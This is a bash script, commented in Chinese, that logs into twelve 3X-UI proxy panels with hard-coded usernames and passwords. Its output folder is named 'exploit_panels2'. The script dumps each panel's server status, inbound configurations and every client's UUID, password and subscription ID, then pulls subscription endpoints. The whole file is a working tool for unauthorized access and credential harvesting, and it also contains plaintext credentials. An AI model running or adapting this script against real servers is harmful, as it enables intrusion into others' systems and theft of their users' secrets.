#!/bin/bash
# 在 107 上：对 12 个 3X-UI 面板做只读接管（登录 + inbounds list + 订阅拉取）
set -u
OUT=/root/02project/22tempfiles/exploit_panels2
mkdir -p "$OUT"

P() {  # tag base user pass
  <REDACTED> tag="$1" base="$2" u="$3" p="$4"
  local jar="$OUT/${tag}.jar"; rm -f "$jar"
  echo "===== $tag | $base | user=$u ====="
  local code; code=$(curl -sk -m 20 -c "$jar" "$base" -o "$OUT/${tag}_login.html" -w "%{http_code}")
  echo "  GET page -> HTTP $code  size=$(stat -c %s "$OUT/${tag}_login.html" 2>/dev/null)"
  for ep in "login" ""; do
    local lj; lj=$(curl -sk -m 20 -b "$jar" -c "$jar" -X POST "${base}${ep}" \
        -H "Content-Type: application/json" -H "Accept: application/json" \
        -d "{\"username\":\"$u\",\"password\":\"$p\"}" -w "|HTTP:%{http_code}" 2>&1)
    echo "  POST ${ep:-<base>} -> ${lj:0:220}"
    case "$lj" in *'"success":true'*|*'"success": true'*) echo "  >>> LOGIN_OK $tag"; break;; esac
  done
  echo "  -- server/status --"; curl -sk -m 20 -b "$jar" -c "$jar" "${base}panel/api/server/status" | sed -n '1,6p'; echo
  echo "  -- inbounds/list (count+ports) --"
  curl -sk -m 25 -b "$jar" -c "$jar" "${base}panel/api/inbounds/list" > "$OUT/${tag}_inbounds.json"
  python3 - "$OUT/${tag}_inbounds.json" <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1]))
    objs=d.get("obj") or d.get("data") or []
    print("   success=%s n_inbounds=%d" % (d.get("success"), len(objs)))
    for i in objs:
        rs=(i.get("streamSettings") or {}).get("realitySettings") or {}
        cl=(i.get("settings") or {}).get("clients") or []
        print("   - port=%s proto=%s remark=%s net=%s sec=%s sni=%s clients=%d up=%s down=%s total=%s pbk=%s sid=%s" % (
            i.get("port"), i.get("protocol"), i.get("remark"),
            (i.get("streamSettings") or {}).get("network"), (i.get("streamSettings") or {}).get("security"),
            (rs.get("serverNames") or [])[:3], len(cl), i.get("up"), i.get("down"), i.get("total"),
            (rs.get("publicKey") or "")[:22], rs.get("shortIds")))
        for c in cl:
            print("       client id=%s email=%s uuid=%s pwd=%s subId=%s" % (c.get("id"), c.get("email"), c.get("id"), c.get("password"), c.get("subId")))
except Exception as e:
    print("   parse_err", e, open(sys.argv[1]).read()[:200])
PY
  echo
}

P "A-host"     "<URL>"       "admin"      "r0pj0F1yy31vk7kn"
P "A-c1"       "<URL>"     "uZUqSAuE"   "dywkABpjKijLECvtmLhL"
P "A-c2"       "<URL>"     "un4byYJM"   "fJPyZfZj69ZvGLq2FE2F"
P "B-c1"       "<URL>"     "uFfHBgJj"   "QhQcTx8rpUXdCERiD7tc"
P "B-c2"       "<URL>"     "u4kKC798"   "csgC4MuYhgd929Db3i8J"
P "C1-c1"      "<URL>"     "uKaTkFXh"   "TNc9n42PtPuTMvFJM6zi"
P "C2-c1"      "<URL>"   "admin"      "y1MHSkhMtUmX8Hzme18E"
P "C2-c2"      "<URL>"     "uUcLJBVF"   "LxHUFFc7Mks5VRjir2eQ"
P "D-c1"       "<URL>"      "uZBzBfnU"   "UEfnt74MFV2nQpviUtCt"
P "E-c1"       "<URL>"     "uNK5VZkw"   "F5pRwxtFjMNzb4MK6ct4"
P "F-c1"       "<URL>"      "ujqRrSrq"   "tPqksPvrFpxWHvPJqXAh"
P "S1-192255"  "<URL>"  "qq137771819" "R5WEYN2zxW9T"

echo "##### SUBSCRIPTION ENDPOINTS (只读拉取) #####"
for s in \
  "<URL>" \
  "<URL>" \
  "<URL>" \
  "<URL>" \
  "<URL>" ; do
  echo "--- $s"; curl -sk -m 20 "$s" | head -c 420; echo; echo
done
echo "PANELS2_DONE"
